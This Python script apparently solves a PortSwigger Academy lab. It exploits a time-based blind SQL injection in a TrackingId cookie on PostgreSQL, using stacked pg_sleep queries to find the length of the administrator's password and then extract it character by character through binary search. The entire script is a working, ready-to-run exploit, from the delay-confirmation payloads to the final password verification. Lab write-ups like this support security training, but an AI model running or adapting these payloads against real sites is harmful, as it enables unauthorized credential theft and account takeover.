import requests, sys, string, time

site = sys.argv[1]
if 'https://' in site:
    site = site.rstrip('/').lstrip('https://')

url = f'https://{site}/'

charset = string.ascii_lowercase + string.digits

# Use 10s sleep like Burp so true/false is unambiguous (avoids false positives from network variance)
SLEEP_SECONDS = 10
SLEEP_THRESHOLD = 8  # response must exceed this to count as "true"
MAX_RETRIES = 3
RETRY_DELAY = 5  # seconds between retries on connection error

def condition_true(cond):
    """Checks whether a SQL condition is true for the administrator row (time-based).
    Args:
        cond (str): SQL expression (e.g. SUBSTRING(password,1,1)='a') to evaluate for administrator.
    Returns:
        bool: True if the condition is true (response took > threshold), False otherwise.
    """
    payload = f"x'%3Bselect case when (username = 'administrator' and {cond}) then pg_sleep({SLEEP_SECONDS}) else pg_sleep(0) end from users--"
    return test_cookie(payload) > SLEEP_THRESHOLD


def test_cookie(cookie_string):
    """Sends a request with the given TrackingId cookie and returns response time.
    Retries on connection errors (e.g. lab timeout, connection reset).
    Args:
        cookie_string (str): Value to send as the TrackingId cookie.
    Returns:
        float: Elapsed time in seconds.
    Raises:
        requests.RequestException: On network error or timeout after retries.
    """
    cookie_data = {'TrackingId': cookie_string}
    last_error = None
    for attempt in range(MAX_RETRIES):
        try:
            resp = requests.get(url, cookies=cookie_data, timeout=25)
            return resp.elapsed.total_seconds()
        except (requests.ConnectionError, requests.exceptions.ChunkedEncodingError) as e:
            last_error = e
            err_str = str(e).lower()
            if "resolve" in err_str or "getaddrinfo" in err_str or "name resolution" in err_str:
                print(f"Lab host could not be resolved (attempt {attempt + 1}/{MAX_RETRIES}).", file=sys.stderr)
            else:
                print(f"Request failed (attempt {attempt + 1}/{MAX_RETRIES}): {e}", file=sys.stderr)
            if attempt < MAX_RETRIES - 1:
                print(f"Retrying in {RETRY_DELAY}s...", file=sys.stderr)
                time.sleep(RETRY_DELAY)
        except requests.RequestException as e:
            print(f"Request failed: {e}", file=sys.stderr)
            raise
    print("\nLab host could not be reached. The lab may have expired.", file=sys.stderr)
    print("Open a new lab in PortSwigger Academy and run this script with the new URL.", file=sys.stderr)
    sys.exit(1)

def next_char(position):
    """Finds the character at a specific position using SUBSTRING (same as Burp solution).
    Uses binary search on the charset to minimize queries.
    Args:
        position (int): The 1-based position of the character to find (1 = first character).
    Returns:
        str: The character at that position.
    """
    chars = charset
    while len(chars) > 1:
        mid = len(chars) // 2
        first_half = chars[:mid]
        char_list = "','".join(first_half)
        if condition_true(f"SUBSTRING(password,{position},1) IN ('{char_list}')"):
            chars = first_half
        else:
            chars = chars[mid:]
    found_char = chars[0]
    if not condition_true(f"SUBSTRING(password,{position},1)='{found_char}'"):
        for test_char in charset:
            if condition_true(f"SUBSTRING(password,{position},1)='{test_char}'"):
                return test_char
        raise ValueError(f"Binary search failed at position {position}")
    return found_char

elapsed = test_cookie("x")
print(f"""Request "x" returned in {elapsed}""")

# Prove time delay works (like Burp: 1=1 then sleep, 1=2 then no sleep)
payload_true = f"x'%3Bselect case when (1=1) then pg_sleep({SLEEP_SECONDS}) else pg_sleep(0) end--"
payload_false = f"x'%3Bselect case when (1=2) then pg_sleep({SLEEP_SECONDS}) else pg_sleep(0) end--"
print(f"Condition (1=1) returned in {test_cookie(payload_true)}")
print(f"Condition (1=2) returned in {test_cookie(payload_false)}")

# Find password length (Burp style: LENGTH(password)>1, >2, ... when false, length = n)
password_length = None
for n in range(1, 50):
    payload = f"x'%3Bselect case when (username='administrator' and length(password)>{n}) then pg_sleep({SLEEP_SECONDS}) else pg_sleep(0) end from users--"
    if test_cookie(payload) <= SLEEP_THRESHOLD:
        password_length = n
        print(f"Length is {password_length}")
        break

if password_length is None:
    print("Error: Could not determine password length.")
    sys.exit(1)

# Recover password character by character using SUBSTRING (Burp style)
password = ""
start = time.time()
for pos in range(1, password_length + 1):
    c = next_char(pos)
    password += c
    print(f"{password} ({pos}/{password_length})")

# Verify the complete password
if condition_true(f"password='{password}'"):
    print(f"Password complete and verified!")
else:
    print(f"Warning: Verification failed.")
    
elapsed_total = time.time() - start
print(f"Done. Found {password}")
print(f"Time elapsed is {elapsed_total}")